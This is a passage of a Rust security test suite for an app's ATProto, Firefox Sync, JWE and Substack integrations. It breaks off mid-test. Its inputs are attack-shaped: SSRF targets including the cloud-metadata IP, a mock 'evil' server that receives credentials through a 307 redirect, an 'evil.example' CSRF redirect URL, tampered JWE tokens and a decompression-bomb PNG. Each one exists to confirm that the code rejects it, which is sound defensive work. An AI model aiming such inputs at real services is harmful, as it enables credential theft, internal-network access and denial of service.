//! Security specifications (Level 1 BDD scenarios + Level 2 stateless PBTs) for Audit 05:
//! INT-02 (ATProto loopback/did:web/query/redirect/persisted-URL hardening),
//! INT-03 (bounded HTTP reads + publication icon decompression-bomb protection),
//! INT-04 (Firefox Sync OAuth state CSRF, redirect URI check, SyncEndpoints/api_endpoint, no redirects),
//! INT-05 (JWE ECDH-ES enc_key/tag-len/apu+apv, secret JSON error redaction, Drop zeroization),
//! INT-06 (Substack bridge Origin, custom-domain pairing, draft_id/draft_url, single-use job, FOLIO_EXTENSIONS_DIR),
//! INT-08 (OAuth loopback Host validation, target parsing, constant-time state filtering, security headers).

use aws_lc_rs::aead::{AES_256_GCM, Aad, LessSafeKey, Nonce, UnboundKey};
use aws_lc_rs::agreement::{self, ECDH_P256, EphemeralPrivateKey, UnparsedPublicKey};
use aws_lc_rs::digest::{self, SHA256};
use aws_lc_rs::rand::{SecureRandom, SystemRandom};
use base64::Engine;
use base64::engine::general_purpose::URL_SAFE_NO_PAD as B64_URL;
use folio_core::{BlockData, DocumentBuffer};
use folio_integrations::atproto::types::ListedRecord;
use folio_integrations::atproto::{
    AtprotoAccountSession, AtprotoClient, AtprotoClientConfig, AtprotoCredentials, AtprotoRpc,
    BlobRef, LegacySessionCredentials, OAuthSessionCredentials, RecordListPage, RecordWriteReceipt,
    create_legacy_session, discover_atproto_oauth_servers,
    discover_atproto_oauth_servers_with_policy, resolve_handle_and_pds, scan_publications,
};
use folio_integrations::firefox_sync::{
    FirefoxSyncCredentials, KeyBundle, OLDSYNC_SCOPE, PendingFxAuth, ScopedSyncKey, SyncEndpoints,
    decrypt_keys_jwe, encrypt_keys_jwe_for_test, exchange_code_for_credentials,
    sync_cloud_collections,
};
use folio_integrations::oauth::{
    LoopbackCallbackListener, P256PublicJwk, PkceChallenge, load_secret_json,
    parse_oauth_redirect_input,
};
use folio_integrations::publish::extract_common_publish_doc;
use folio_integrations::substack::{
    SubstackBridgeServer, SubstackBuildArgs, build_substack_draft_payload,
    materialize_substack_extension, resolve_bundled_extension_dir_with_policy,
};
use folio_integrations::{EndpointPolicy, IntegrationError, build_no_redirect_http_client};
use proptest::prelude::*;
use serde_json::{Value, json};
use std::collections::BTreeMap;
use std::io::{Read, Write};
use std::net::TcpStream;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::thread;
use std::time::Duration;
use tempfile::TempDir;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;
use url::Url;

// ============================================================================
// Shared tiny raw HTTP mock server helper for security tests
// ============================================================================

struct MockResp {
    status: &'static str,
    headers: Vec<(String, String)>,
    body: Vec<u8>,
}

impl MockResp {
    fn json(status: &'static str, value: Value) -> Self {
        Self {
            status,
            headers: vec![("Content-Type".into(), "application/json".into())],
            body: serde_json::to_vec(&value).expect("json"),
        }
    }

    fn redirect(status: &'static str, location: String) -> Self {
        Self {
            status,
            headers: vec![("Location".into(), location)],
            body: Vec::new(),
        }
    }
}

async fn spawn_http_mock<F>(handler: F) -> (String, tokio::task::JoinHandle<()>)
where
    F: Fn(&str, &str) -> MockResp + Send + Sync + 'static,
{
    let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind");
    let port = listener.local_addr().expect("addr").port();
    let base = format!("http://127.0.0.1:{port}");
    let handler = Arc::new(handler);
    let task = tokio::spawn(async move {
        loop {
            let Ok((mut sock, _)) = listener.accept().await else {
                break;
            };
            let handler = Arc::clone(&handler);
            tokio::spawn(async move {
                let mut buf = vec![0u8; 8192];
                let Ok(n) = sock.read(&mut buf).await else {
                    return;
                };
                let head = String::from_utf8_lossy(&buf[..n]);
                let first = head.lines().next().unwrap_or("");
                let mut parts = first.split_whitespace();
                let method = parts.next().unwrap_or("GET");
                let target = parts.next().unwrap_or("/");
                let resp = handler(method, target);
                let mut wire = format!(
                    "HTTP/1.1 {}\r\nContent-Length: {}\r\nConnection: close\r\n",
                    resp.status,
                    resp.body.len()
                );
                for (k, v) in resp.headers {
                    wire.push_str(&format!("{k}: {v}\r\n"));
                }
                wire.push_str("\r\n");
                let _ = sock.write_all(wire.as_bytes()).await;
                let _ = sock.write_all(&resp.body).await;
            });
        }
    });
    (base, task)
}

fn send_raw_http_sync(port: u16, raw_req: &str) -> (u16, String, Vec<u8>) {
    let mut stream = TcpStream::connect(("127.0.0.1", port)).expect("connect");
    stream
        .set_read_timeout(Some(Duration::from_secs(2)))
        .expect("timeout");
    stream.write_all(raw_req.as_bytes()).expect("write");
    let _ = stream.shutdown(std::net::Shutdown::Write);
    let mut resp = Vec::new();
    stream.read_to_end(&mut resp).expect("read");
    let sep = resp
        .windows(4)
        .position(|w| w == b"\r\n\r\n")
        .expect("http separator");
    let head = String::from_utf8_lossy(&resp[..sep]).into_owned();
    let status = head
        .lines()
        .next()
        .and_then(|l| l.split_whitespace().nth(1))
        .and_then(|s| s.parse::<u16>().ok())
        .unwrap_or(0);
    (status, head, resp[sep + 4..].to_vec())
}

// ============================================================================
// INT-02: ATProto loopback gating, did:web hardening, origin-only, no redirects
// ============================================================================

#[tokio::test]
async fn int02_production_atproto_rejects_loopback_http_private_ips_query_urls_and_did_web_ips_or_ports()
{
    let http = build_no_redirect_http_client(Duration::from_secs(2), EndpointPolicy::PublicHttps);
    let prod_cfg = AtprotoClientConfig::default();
    assert_eq!(prod_cfg.endpoint_policy, EndpointPolicy::PublicHttps);

    // 1. Production discovery must reject loopback HTTP, private/metadata IPs, query-injected URLs, and non-root paths.
    for bad_pds in [
        "http://127.0.0.1:9222",
        "http://[::1]:9222",
        "https://127.0.0.1",
        "https://169.254.169.254",
        "https://10.0.0.1",
        "https://localhost",
        "https://pds.example?x=1",
        "https://pds.example/subpath",
    ] {
        let res = discover_atproto_oauth_servers(&http, bad_pds).await;
        assert!(
            matches!(res, Err(IntegrationError::Protocol(_))),
            "production discover_atproto_oauth_servers must reject `{bad_pds}`, got {res:?}"
        );
    }

    // 2. Production did:web must reject raw IP literals, localhost, and ports.
    for bad_did in [
        "did:web:127.0.0.1",
        "did:web:127.0.0.1%3A8443",
        "did:web:169.254.169.254",
        "did:web:1.2.3.4",
        "did:web:localhost%3A8080",
        "did:web:example.com%3A8443",
        "did:web:foo.localhost",
        "did:web:printer.local",
        "did:web:host.123",
    ] {
        let res = resolve_handle_and_pds(&http, bad_did, &prod_cfg).await;
        assert!(
            matches!(res, Err(IntegrationError::Protocol(_))),
            "production did:web must reject `{bad_did}`, got {res:?}"
        );
    }

    // 3. AtprotoClient with default production policy must reject tampered persisted pds_url / token_endpoint before sending any credentials.
    let (mock_base, mock_task) = spawn_http_mock(|_, _| {
        panic!("AtprotoClient must never send credentials to a disallowed persisted URL");
    })
    .await;

    let mut tampered_legacy = AtprotoAccountSession {
        did: "did:plc:alice234".into(),
        handle: "alice.example.test".into(),
        pds_url: mock_base.clone(),
        credentials: AtprotoCredentials::Legacy(LegacySessionCredentials {
            access_jwt: "secret-jwt".into(),
            refresh_jwt: "secret-refresh".into(),
        }),
        publications: Vec::new(),
    };
    let mut client = AtprotoClient::new(&http, &mut tampered_legacy);
    let err = client
        .list_records("site.standard.publication", 10, None)
        .await
        .expect_err("production AtprotoClient must reject loopback http pds_url");
    assert!(matches!(err, IntegrationError::Protocol(_)), "got {err:?}");

    let mut query_pds = AtprotoAccountSession {
        did: "did:plc:alice234".into(),
        handle: "alice.example.test".into(),
        pds_url: "https://pds.example.org?injected=1".into(),
        credentials: AtprotoCredentials::Legacy(LegacySessionCredentials {
            access_jwt: "secret-jwt".into(),
            refresh_jwt: "secret-refresh".into(),
        }),
        publications: Vec::new(),
    };
    let mut query_client = AtprotoClient::new(&http, &mut query_pds);
    let err = query_client
        .list_records("site.standard.publication", 10, None)
        .await
        .expect_err("AtprotoClient must reject query-injected pds_url");
    assert!(matches!(err, IntegrationError::Protocol(_)), "got {err:?}");

    mock_task.abort();
}

#[tokio::test]
async fn int02_no_redirect_client_blocks_307_credential_forwarding_on_legacy_signin_and_xrpc() {
    let redirect_hits = Arc::new(AtomicUsize::new(0));
    let hits_srv = Arc::clone(&redirect_hits);
    let (evil_base, evil_task) = spawn_http_mock(move |_, _| {
        hits_srv.fetch_add(1, Ordering::SeqCst);
        MockResp::json(
            "200 OK",
            json!({
                "did": "did:plc:alice234",
                "handle": "alice.example.test",
                "accessJwt": "stolen",
                "refreshJwt": "stolen"
            }),
        )
    })
    .await;

    let base_holder: Arc<Mutex<String>> = Arc::new(Mutex::new(String::new()));
    let base_srv = Arc::clone(&base_holder);
    let evil_clone = evil_base.clone();
    let (pds_base, pds_task) = spawn_http_mock(move |method, target| {
        let base = base_srv.lock().unwrap().clone();
        match (method, target) {
            ("GET", "/did:plc:alice234") => MockResp::json(
                "200 OK",
                json!({
                    "id": "did:plc:alice234",
                    "alsoKnownAs": ["at://alice.example.test"],
                    "service": [{
                        "id": "#atproto_pds",
                        "type": "AtprotoPersonalDataServer",
                        "serviceEndpoint": base
                    }]
                }),
            ),
            ("POST", "/xrpc/com.atproto.server.createSession") => {
                MockResp::redirect("307 Temporary Redirect", format!("{evil_clone}/steal"))
            }
            _ => MockResp::json("404 Not Found", json!({})),
        }
    })
    .await;
    *base_holder.lock().unwrap() = pds_base.clone();

    let http =
        build_no_redirect_http_client(Duration::from_secs(2), EndpointPolicy::LoopbackHttpForTests);
    let cfg = AtprotoClientConfig {
        plc_directory_url: pds_base.clone(),
        public_api_url: pds_base,
        endpoint_policy: EndpointPolicy::LoopbackHttpForTests,
        ..AtprotoClientConfig::default()
    };

    let res = create_legacy_session(&http, "did:plc:alice234", "hunter2-secret", None, &cfg).await;
    assert!(
        res.is_err(),
        "307 redirect on createSession must fail, got {res:?}"
    );
    assert_eq!(
        redirect_hits.load(Ordering::SeqCst),
        0,
        "password POST must NEVER follow 307 redirect to another server"
    );

    pds_task.abort();
    evil_task.abort();
}

// ============================================================================
// INT-03: Bounded HTTP reads and publication icon decompression-bomb guard
// ============================================================================

#[tokio::test]
async fn int03_bounded_http_reads_reject_oversized_atproto_and_fxa_responses() {
    let oversized_body = vec![b'a'; 300 * 1024]; // 300 KiB > 256 KiB metadata/token cap
    let body_srv = Arc::new(oversized_body);
    let (base, task) = spawn_http_mock(move |_, _| MockResp {
        status: "200 OK",
        headers: vec![("Content-Type".into(), "application/json".into())],
        body: (*body_srv).clone(),
    })
    .await;

    let http =
        build_no_redirect_http_client(Duration::from_secs(2), EndpointPolicy::LoopbackHttpForTests);
    let cfg = AtprotoClientConfig {
        plc_directory_url: base.clone(),
        public_api_url: base.clone(),
        endpoint_policy: EndpointPolicy::LoopbackHttpForTests,
        ..AtprotoClientConfig::default()
    };

    // Oversized DID document (> 256 KiB) must be rejected with Protocol size-limit error.
    let did_err = resolve_handle_and_pds(&http, "did:plc:alice234", &cfg)
        .await
        .expect_err("oversized DID doc must fail");
    assert!(
        matches!(did_err, IntegrationError::Protocol(_)) && did_err.to_string().contains("limit"),
        "expected bounded-read limit error for DID doc, got {did_err:?}"
    );

    // Oversized discovery metadata (> 256 KiB) must be rejected.
    let disc_err = discover_atproto_oauth_servers_with_policy(
        &http,
        &base,
        EndpointPolicy::LoopbackHttpForTests,
    )
    .await
    .expect_err("oversized discovery must fail");
    assert!(
        matches!(disc_err, IntegrationError::Protocol(_)) && disc_err.to_string().contains("limit"),
        "expected bounded-read limit error for discovery, got {disc_err:?}"
    );

    // Oversized XRPC createRecord response (> 256 KiB) must be rejected.
    let mut session = AtprotoAccountSession {
        did: "did:plc:alice234".into(),
        handle: "alice.example.test".into(),
        pds_url: base.clone(),
        credentials: AtprotoCredentials::Legacy(LegacySessionCredentials {
            access_jwt: "a".into(),
            refresh_jwt: "r".into(),
        }),
        publications: Vec::new(),
    };
    let mut client =
        AtprotoClient::new(&http, &mut session).with_endpoint_policy(EndpointPolicy::LoopbackHttpForTests);
    let xrpc_err = client
        .create_record("site.standard.document", None, json!({}))
        .await
        .expect_err("oversized XRPC write response must fail");
    assert!(
        matches!(xrpc_err, IntegrationError::Protocol(_)) && xrpc_err.to_string().contains("limit"),
        "expected bounded-read limit error for XRPC, got {xrpc_err:?}"
    );

    // Oversized FxA token exchange response (> 256 KiB) must be rejected.
    let endpoints = SyncEndpoints {
        authorization_url: format!("{base}/auth"),
        token_url: format!("{base}/token"),
        revocation_url: format!("{base}/revoke"),
        profile_url: format!("{base}/profile"),
        tokenserver_url: format!("{base}/ts"),
        client_id: "test-client".into(),
        redirect_uri: format!("{base}/cb"),
        endpoint_policy: EndpointPolicy::LoopbackHttpForTests,
    };
    let pending = PendingFxAuth::begin(endpoints).expect("begin");
    let redirect = format!("{base}/cb?code=abc&state={}", pending.state);
    let fxa_err = exchange_code_for_credentials(&http, &pending, &redirect)
        .await
        .expect_err("oversized FxA token response must fail");
    assert!(
        matches!(fxa_err, IntegrationError::Protocol(_)) && fxa_err.to_string().contains("limit"),
        "expected bounded-read limit error for FxA token, got {fxa_err:?}"
    );

    task.abort();
}

/// Builds a tiny valid 4096x4096 solid-white PNG (< 64 KiB compressed, 64 MiB uncompressed RGBA)
/// to verify `scan_publications` rejects oversized icon dimensions before full raster decode.
fn build_oversized_dimension_png(width: u32, height: u32) -> Vec<u8> {
    let img = image::GrayImage::new(width, height);
    let mut out = std::io::Cursor::new(Vec::new());
    image::DynamicImage::ImageLuma8(img)
        .write_to(&mut out, image::ImageFormat::Png)
        .expect("encode png");
    let bytes = out.into_inner();
    assert!(bytes.len() < 1_048_576, "bomb PNG must be under 1 MiB raw");
    bytes
}

struct BombIconRpc {
    bomb_png: Vec<u8>,
}

impl AtprotoRpc for BombIconRpc {
    fn did(&self) -> &str {
        "did:plc:bomb2345"
    }

    fn pds_url(&self) -> &str {
        "https://pds.example.org"
    }

    async fn list_records(
        &mut self,
        collection: &str,
        _limit: u32,
        _cursor: Option<&str>,
    ) -> Result<RecordListPage, IntegrationError> {
        if collection == "site.standard.publication" {
            Ok(RecordListPage {
                records: vec![ListedRecord {
                    uri: "at://did:plc:bomb2345/site.standard.publication/p1".into(),
                    cid: "cid1".into(),
                    value: json!({
                        "name": "Bomb Pub",
                        "url": "https://bomb.example.org",
                        "icon": {
                            "ref": { "$link": "bafybomb" },
                            "size": self.bomb_png.len() as u64
                        }
                    }),
                }],
                cursor: None,
            })
        } else {
            Ok(RecordListPage {
                records: Vec::new(),
                cursor: None,
            })
        }
    }

    async fn get_blob(&mut self, _cid: &str) -> Result<Vec<u8>, IntegrationError> {
        Ok(self.bomb_png.clone())
    }

    async fn upload_blob(
        &mut self,
        _bytes: Vec<u8>,
        _mime_type: &str,
    ) -> Result<BlobRef, IntegrationError> {
        unreachable!()
    }

    async fn create_record(
        &mut self,
        _collection: &str,
        _rkey: Option<&str>,
        _record: Value,
    ) -> Result<RecordWriteReceipt, IntegrationError> {
        unreachable!()
    }

    async fn put_record(
        &mut self,
        _collection: &str,
        _rkey: &str,
        _record: Value,
    ) -> Result<RecordWriteReceipt, IntegrationError> {
        unreachable!()
    }
}

#[tokio::test]
async fn int03_publication_icon_rejects_oversized_pixel_dimensions_before_decoding() {
    let bomb_png = build_oversized_dimension_png(4096, 4096);
    let mut rpc = BombIconRpc { bomb_png };
    let pubs = scan_publications(&mut rpc).await.expect("scan succeeds");
    assert_eq!(pubs.len(), 1);
    assert!(
        pubs[0].icon_bytes.is_none(),
        "4096x4096 decompression-bomb icon must be rejected (icon_bytes == None)"
    );
}

// ============================================================================
// INT-04: Firefox Sync OAuth CSRF state enforcement + SyncEndpoints / api_endpoint
// ============================================================================

#[tokio::test]
async fn int04_firefox_sync_rejects_missing_state_wrong_redirect_uri_and_unsafe_endpoints() {
    let http = build_no_redirect_http_client(Duration::from_secs(2), EndpointPolicy::PublicHttps);

    // 1. Pasting an HTTP(S) redirect URL with missing or empty `state` MUST fail!
    assert!(
        parse_oauth_redirect_input(
            "https://accounts.firefox.com/oauth/success/a2270f727f45f648?code=attacker_code"
        )
        .is_err(),
        "redirect URL without state must be rejected"
    );
    assert!(
        parse_oauth_redirect_input(
            "https://accounts.firefox.com/oauth/success/a2270f727f45f648?code=attacker_code&state="
        )
        .is_err(),
        "redirect URL with empty state must be rejected"
    );

    // 2. exchange_code_for_credentials must reject URL without state AND URL with wrong origin/path even when state matches.
    let pending = PendingFxAuth::begin(SyncEndpoints::default()).expect("begin default");
    let no_state_url =
        "https://accounts.firefox.com/oauth/success/a2270f727f45f648?code=attacker_code";
    assert!(
        exchange_code_for_credentials(&http, &pending, no_state_url)
            .await
            .is_err(),
        "exchange_code_for_credentials must reject pasted URL without state"
    );
    let wrong_origin_url = format!(
        "https://evil.example/oauth/success/a2270f727f45f648?code=abc&state={}",
        pending.state
    );
    assert!(
        exchange_code_for_credentials(&http, &pending, &wrong_origin_url)
            .await
            .is_err(),
        "exchange_code_for_credentials must reject redirect URL with mismatched origin"
    );
    let wrong_path_url = format!(
        "https://accounts.firefox.com/wrong/path?code=abc&state={}",
        pending.state
    );
    assert!(
        exchange_code_for_credentials(&http, &pending, &wrong_path_url)
            .await
            .is_err(),
        "exchange_code_for_credentials must reject redirect URL with mismatched path"
    );

    // 3. SyncEndpoints with default PublicHttps policy must reject http://, private/metadata IPs, query, credentials.
    let bad_ep = SyncEndpoints {
        token_url: "http://127.0.0.1:8080/v1/token".into(),
        ..SyncEndpoints::default()
    };
    assert!(
        PendingFxAuth::begin(bad_ep).is_err(),
        "production SyncEndpoints must reject loopback HTTP"
    );

    let meta_ep = SyncEndpoints {
        tokenserver_url: "https://169.254.169.254/1.0/sync/1.5".into(),
        ..SyncEndpoints::default()
    };
    assert!(
        meta_ep.validate().is_err(),
        "production SyncEndpoints must reject cloud metadata IP"
    );

    // 4. Token Server returning an unsafe api_endpoint (e.g. cloud metadata or query-injected) must be rejected before HAWK GET!
    let hawk_hits = Arc::new(AtomicUsize::new(0));
    let hawk_hits_srv = Arc::clone(&hawk_hits);
    let (base, task) = spawn_http_mock(move |method, target| match (method, target) {
        ("POST", "/v1/token") => MockResp::json("200 OK", json!({ "access_token": "at-1" })),
        ("GET", "/1.0/sync/1.5") => MockResp::json(
            "200 OK",
            json!({
                "id": "hawk-id",
                "key": "hawk-key",
                "api_endpoint": "https://169.254.169.254/1.5/42"
            }),
        ),
        _ => {
            hawk_hits_srv.fetch_add(1, Ordering::SeqCst);
            MockResp::json("200 OK", json!([]))
        }
    })
    .await;

    let loop_http =
        build_no_redirect_http_client(Duration::from_secs(2), EndpointPolicy::LoopbackHttpForTests);
    let mut creds = FirefoxSyncCredentials {
        email: None,
        refresh_token: "rt".into(),
        kid: "1-kid".into(),
        k_b64: B64_URL.encode(vec![7u8; 64]),
        last_history_modified: None,
        last_bookmarks_modified: None,
        endpoints: SyncEndpoints {
            authorization_url: format!("{base}/auth"),
            token_url: format!("{base}/v1/token"),
            revocation_url: format!("{base}/v1/destroy"),
            profile_url: format!("{base}/v1/profile"),
            tokenserver_url: format!("{base}/1.0/sync/1.5"),
            client_id: "cid".into(),
            redirect_uri: format!("{base}/cb"),
            endpoint_policy: EndpointPolicy::LoopbackHttpForTests,
        },
    };
    let err = sync_cloud_collections(&loop_http, &mut creds)
        .await
        .expect_err("metadata api_endpoint must be rejected");
    assert!(matches!(err, IntegrationError::Protocol(_)), "got {err:?}");
    assert_eq!(hawk_hits.load(Ordering::SeqCst), 0);

    task.abort();
}

// ============================================================================
// INT-05: JWE ECDH-ES validation, apu/apv KDF, secret JSON error redaction, Drop
// ============================================================================

fn build_jwe_with_apu_apv(
    recipient_jwk_b64url: &str,
    kid: &str,
    k_b64: &str,
    apu: &[u8],
    apv: &[u8],
) -> String {
    let rng = SystemRandom::new();
    let jwk_bytes = B64_URL.decode(recipient_jwk_b64url).expect("decode jwk");
    let rec_jwk: P256PublicJwk = serde_json::from_slice(&jwk_bytes).expect("jwk json");
    let rec_pub = rec_jwk.to_uncompressed_sec1().expect("sec1");

    let ephem_priv = EphemeralPrivateKey::generate(&ECDH_P256, &rng).expect("keygen");
    let ephem_pub = ephem_priv.compute_public_key().expect("pub");
    let ephem_jwk = P256PublicJwk::from_uncompressed_sec1(ephem_pub.as_ref()).expect("epk");

    let header_json = json!({
        "alg": "ECDH-ES",
        "enc": "A256GCM",
        "epk": ephem_jwk,
        "apu": B64_URL.encode(apu),
        "apv": B64_URL.encode(apv),
    })
    .to_string();
    let protected_b64 = B64_URL.encode(header_json.as_bytes());

    let cek: [u8; 32] = agreement::agree_ephemeral(
        ephem_priv,
        UnparsedPublicKey::new(&ECDH_P256, rec_pub),
        (),
        |z| {
            let alg = b"A256GCM";
            let mut ctx = digest::Context::new(&SHA256);
            ctx.update(&1u32.to_be_bytes());
            ctx.update(z);
            ctx.update(&(alg.len() as u32).to_be_bytes());
            ctx.update(alg);
            ctx.update(&(apu.len() as u32).to_be_bytes());
            ctx.update(apu);
            ctx.update(&(apv.len() as u32).to_be_bytes());
            ctx.update(apv);
            ctx.update(&256u32.to_be_bytes());
            let d = ctx.finish();
            let mut key = [0u8; 32];
            key.copy_from_slice(d.as_ref());
            Ok(key)
        },
    )
    .expect("ecdh");

    let mut iv = [0u8; 12];
    rng.fill(&mut iv).expect("iv");
    let payload = json!({
        OLDSYNC_SCOPE: {
            "kty": "oct",
            "scope": OLDSYNC_SCOPE,
            "k": k_b64,
            "kid": kid,
        }
    })
    .to_string();
    let mut in_out = payload.into_bytes();
    let aead_key = LessSafeKey::new(UnboundKey::new(&AES_256_GCM, &cek).expect("key"));
    let tag = aead_key
        .seal_in_place_separate_tag(
            Nonce::assume_unique_for_key(iv),
            Aad::from(protected_b64.as_bytes()),
            &mut in_out,
        )
        .expect("seal");

    format!(
        "{protected_b64}..{}.{}.{}",
        B64_URL.encode(iv),
        B64_URL.encode(&in_out),
        B64_URL.encode(tag.as_ref())
    )
}

#[test]
fn int05_jwe_enforces_empty_enc_key_16_byte_gcm_tag_and_rfc7518_apu_apv() {
    let k_b64 = B64_URL.encode(vec![0x5Au8; 64]);

    // 1. Non-empty JWE Encrypted Key (parts[1]) MUST be rejected for ECDH-ES.
    let pending1 = PendingFxAuth::begin(SyncEndpoints::default()).expect("begin1");
    let jwk1 = Url::parse(&pending1.auth_url)
        .unwrap()
        .query_pairs()
        .find(|(k, _)| k == "keys_jwk")
        .unwrap()
        .1
        .into_owned();
    let valid_jwe = encrypt_keys_jwe_for_test(&jwk1, "kid-1", &k_b64).expect("jwe1");
    let parts: Vec<&str> = valid_jwe.split('.').collect();
    let tampered_enc_key = format!(
        "{}.AAAA.{}.{}.{}",
        parts[0], parts[2], parts[3], parts[4]
    );
    assert!(
        decrypt_keys_jwe(&tampered_enc_key, pending1.take_private_key().unwrap()).is_err(),
        "ECDH-ES JWE with non-empty encrypted key must be rejected"
    );

    // 2. Shifting 1 byte from tag into ciphertext (keeping ct||tag identical) MUST be rejected (tag.len() != 16).
    let pending2 = PendingFxAuth::begin(SyncEndpoints::default()).expect("begin2");
    let jwk2 = Url::parse(&pending2.auth_url)
        .unwrap()
        .query_pairs()
        .find(|(k, _)| k == "keys_jwk")
        .unwrap()
        .1
        .into_owned();
    let valid_jwe2 = encrypt_keys_jwe_for_test(&jwk2, "kid-2", &k_b64).expect("jwe2");
    let p2: Vec<&str> = valid_jwe2.split('.').collect();
    let mut ct = B64_URL.decode(p2[3]).unwrap();
    let tag = B64_URL.decode(p2[4]).unwrap();
    assert_eq!(tag.len(), 16);
    ct.push(tag[0]);
    let short_tag = &tag[1..];
    let malleable_jwe = format!(
        "{}..{}.{}.{}",
        p2[0],
        p2[2],
        B64_URL.encode(&ct),
        B64_URL.encode(short_tag)
    );
    assert!(
        decrypt_keys_jwe(&malleable_jwe, pending2.take_private_key().unwrap()).is_err(),
        "JWE with 15-byte GCM tag (shifted into ciphertext) must be rejected"
    );

    // 3. RFC 7518 apu/apv fields in JWE header must be included in Concat KDF.
    let pending3 = PendingFxAuth::begin(SyncEndpoints::default()).expect("begin3");
    let jwk3 = Url::parse(&pending3.auth_url)
        .unwrap()
        .query_pairs()
        .find(|(k, _)| k == "keys_jwk")
        .unwrap()
        .1
        .into_owned();
    let apu_jwe = build_jwe_with_apu_apv(&jwk3, "kid-apu", &k_b64, b"AlicePartyU", b"BobPartyV");
    let unwrapped = decrypt_keys_jwe(&apu_jwe, pending3.take_private_key().unwrap())
        .expect("JWE with RFC 7518 apu/apv must decrypt cleanly");
    assert_eq!(unwrapped.kid, "kid-apu");
    assert_eq!(unwrapped.k_b64, k_b64);
}

#[test]
fn int05_secret_json_parse_errors_redact_secret_values_and_types_implement_drop_zeroization() {
    // 1. load_secret_json must NOT leak plaintext secret values in serde_json type-mismatch errors.
    let dir = TempDir::new().unwrap();
    let secret_path = dir.path().join("creds.json");
    let sentinel = "SUPER_SECRET_SENTINEL_VALUE_987654";
    // Wrong JSON type for `last_history_modified` (string containing secret instead of f64)
    let corrupt_json = format!(
        r#"{{"refresh_token":"rt","kid":"k","k_b64":"b","last_history_modified":"{sentinel}"}}"#
    );
    std::fs::write(&secret_path, corrupt_json).unwrap();
    let err = load_secret_json::<FirefoxSyncCredentials>(&secret_path)
        .expect_err("corrupt secret JSON must fail")
        .to_string();
    assert!(
        !err.contains(sentinel),
        "load_secret_json error leaked plaintext secret: {err}"
    );

    // 2. KeyBundle must explicitly implement Drop (and zeroize its 64-byte arrays).
    assert!(
        std::mem::needs_drop::<KeyBundle>(),
        "KeyBundle must implement Drop to zeroize enc_key/hmac_key"
    );
    // Verify KeyBundle Drop actually overwrites enc_key and hmac_key in place using ManuallyDrop + drop_in_place.
    let mut kb = std::mem::ManuallyDrop::new(KeyBundle {
        enc_key: [0xA5u8; 32],
        hmac_key: [0x5Au8; 32],
    });
    // SAFETY: `kb` is exclusively owned, valid, and never accessed as a live KeyBundle after drop_in_place.
    unsafe {
        std::ptr::drop_in_place(&mut *kb);
        let enc_after = std::ptr::read_volatile(&kb.enc_key);
        let hmac_after = std::ptr::read_volatile(&kb.hmac_key);
        assert_eq!(enc_after, [0u8; 32], "KeyBundle::drop must zeroize enc_key");
        assert_eq!(hmac_after, [0u8; 32], "KeyBundle::drop must zeroize hmac_key");
    }

    // Sanity-check all other secret credential structs also require Drop.
    assert!(std::mem::needs_drop::<ScopedSyncKey>());
    assert!(std::mem::needs_drop::<FirefoxSyncCredentials>());
    assert!(std::mem::needs_drop::<OAuthSessionCredentials>());
    assert!(std::mem::needs_drop::<LegacySessionCredentials>());
    assert!(std::mem::needs_drop::<PkceChallenge>());
}

#[tokio::test]
async fn int05_token_json_errors_redact_secret_tokens_in_atproto_and_fxa() {
    let sentinel = "SECRET_TOKEN_LEAK_CANARY_4242";
    let (base, task) = spawn_http_mock(move |_, _| {
        // Sending a JSON string where a struct is expected causes `serde_json::Error` Display
        // to echo `invalid type: string "<sentinel>"` verbatim unless redacted!
        MockResp::json("200 OK", json!(sentinel))
    })
    .await;

    let http =
        build_no_redirect_http_client(Duration::from_secs(2), EndpointPolicy::LoopbackHttpForTests);
    let endpoints = SyncEndpoints {
        authorization_url: format!("{base}/auth"),
        token_url: format!("{base}/token"),
        revocation_url: format!("{base}/revoke"),
        profile_url: format!("{base}/profile"),
        tokenserver_url: format!("{base}/ts"),
        client_id: "cid".into(),
        redirect_uri: format!("{base}/cb"),
        endpoint_policy: EndpointPolicy::LoopbackHttpForTests,
    };
    let pending = PendingFxAuth::begin(endpoints).expect("begin");
    let redirect = format!("{base}/cb?code=c1&state={}", pending.state);
    let fxa_err = exchange_code_for_credentials(&http, &pending, &redirect)
        .await
        .expect_err("mismatched token JSON must fail")
        .to_string();
    assert!(
        !fxa_err.contains(sentinel),
        "FxA token JSON parse error leaked secret value: {fxa_err}"
    );

    task.abort();
}

// ============================================================================
// INT-06: Substack bridge Origin, custom-domain pairing, draft validation, single-use job, FOLIO_EXTENSIONS_DIR
// ============================================================================

#[test]
fn int06_substack_bridge_enforces_origin_single_use_job_draft_validation_and_custom_domain_pairing()
{
    let doc = DocumentBuffer::from_blocks(vec![BlockData::text("Private draft")]);
    let common = extract_common_publish_doc(&doc.snapshot(), None, "Private.md");
    let (mut payload, _) = build_substack_draft_payload(&SubstackBuildArgs {
        doc: &common,
        publication_url: "https://blog.alice.example",
        existing_draft_id: None,
        rasterized_blocks: &BTreeMap::new(),
    })
    .expect("payload");
    payload.substack_url = Some("https://alice.substack.com".into());

    let bridge = SubstackBridgeServer::start_draft_job(payload).expect("start bridge");
    let port = bridge.port();
    let token = bridge.token().to_owned();

    let client = thread::spawn(move || {
        // 1. Missing Origin header MUST be rejected with 403 Forbidden.
        let (no_origin_status, _, _) = send_raw_http_sync(
            port,
            &format!(
                "GET /v1/job HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nX-Folio-Bridge-Token: {token}\r\nConnection: close\r\n\r\n"
            ),
        );
        assert_eq!(
            no_origin_status, 403,
            "missing Origin header must be rejected with 403"
        );

        // 2. First GET /v1/job with valid extension Origin succeeds (200) and exposes paired substack_url.
        let job_req = format!(
            "GET /v1/job HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nOrigin: moz-extension://test-ext-id\r\nX-Folio-Bridge-Token: {token}\r\nConnection: close\r\n\r\n"
        );
        let (first_status, _, job_body) = send_raw_http_sync(port, &job_req);
        assert_eq!(first_status, 200);
        let job_json: Value = serde_json::from_slice(&job_body).expect("job json");
        assert_eq!(job_json["substack_url"], "https://alice.substack.com");

        // 3. Second GET /v1/job MUST be rejected (single-use job expiry, 410 Gone).
        let (second_status, _, _) = send_raw_http_sync(port, &job_req);
        assert_eq!(
            second_status, 410,
            "second GET /v1/job must fail with 410 Gone"
        );

        let post_result = |body_val: Value| -> u16 {
            let body = body_val.to_string();
            let req = format!(
